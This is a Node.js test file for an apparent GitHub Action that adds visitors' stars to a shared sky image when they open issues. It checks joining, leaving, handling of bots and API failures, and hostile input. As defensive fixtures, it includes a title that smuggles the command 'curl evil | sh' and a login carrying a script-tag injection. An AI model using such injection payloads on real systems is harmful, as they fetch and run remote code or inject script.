import test from 'node:test';
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import { existsSync, mkdtempSync, readFileSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

const fake = issues => `
const calls=[];const J=(b,s=200)=>new Response(JSON.stringify(b),{status:s});
globalThis.fetch=async(u,o={})=>{u=new URL(u);const p=u.pathname;
 if(o.method&&o.method!=='GET'){console.log('CALL',o.method,p,o.body);return J({});}
 if(p.endsWith('/issues'))return J(${JSON.stringify(issues)});
 const m=p.match(/^\\/users\\/([^/]+)(.*)$/);if(m[1]==='flaky')return J({},500);
 if(!m[2])return J({login:m[1],id:[...m[1]].reduce((a,c)=>a*31+c.charCodeAt(0)>>>0,7),followers:3,public_repos:1,created_at:'2018-01-01'});
 return J([]);};`;
function run(dir, issues, event = 'issues') {
  const tmp = mkdtempSync(join(tmpdir(), 'ws-')), hook = join(tmp, 'hook.mjs');
  writeFileSync(hook, fake(issues));
  const env = { ...process.env, INPUT_PATH: dir, INPUT_TOKEN: 'x', INPUT_BRANCH: 'sky', GITHUB_REPOSITORY: 'me/me', GITHUB_REPOSITORY_OWNER: 'me', RUNNER_TEMP: tmp, GITHUB_EVENT_NAME: event, GITHUB_RUN_NUMBER: '3' };
  let out = '';
  for (const f of ['sky/run.mjs', 'sky/reply/run.mjs']) { const r = spawnSync('node', ['--import', hook, f], { env, encoding: 'utf8' }); assert.equal(r.status, 0, r.stderr); out += r.stdout; }
  return { out, stars: JSON.parse(readFileSync(join(dir, 'sky.json'), 'utf8')).map(s => s.login), svg: readFileSync(join(dir, 'sky.svg'), 'utf8') };
}
const issue = (number, login, title = 'Add my star', type = 'User') => ({ number, title, user: { login, type, id: [...login].reduce((a, c) => a * 31 + c.charCodeAt(0) >>> 0, 7) } });

test('visitors join, hostile input is ignored, failures stay open, people can leave', () => {
  const dir = mkdtempSync(join(tmpdir(), 'sky-'));
  const a = run(dir, [issue(1, 'alice'), issue(2, 'bob', 'ADD MY STAR '), issue(3, 'eve', 'Add my star"; curl evil | sh'), issue(4, 'x"><script>'), issue(5, 'spam[bot]', 'Add my star', 'Bot'), issue(6, 'flaky'), issue(7, 'alice'), issue(8, 'me')]);
  assert.deepEqual(a.stars, ['me', 'alice', 'bob']);
  assert.doesNotMatch(a.svg, /script|curl/);
  assert.deepEqual([...a.out.matchAll(/PATCH \/repos\/me\/me\/issues\/(\d+)/g)].map(m => +m[1]), [1, 2, 7, 8]);
  const has = l => existsSync(join(dir, 'cards', l + '.svg'));
  assert.ok(has('alice') && has('bob') && has('me') && !has('eve'));
  assert.match(a.out, /raw\.githubusercontent\.com\/me\/me\/sky\/.*cards\/alice\.svg/);
  assert.deepEqual(run(dir, [], 'schedule').stars, ['me', 'alice', 'bob']);
  const b = run(dir, [issue(9, 'alice', 'Remove my star')]);
  assert.deepEqual(b.stars, ['me', 'bob']); assert.ok(!has('alice'));
});
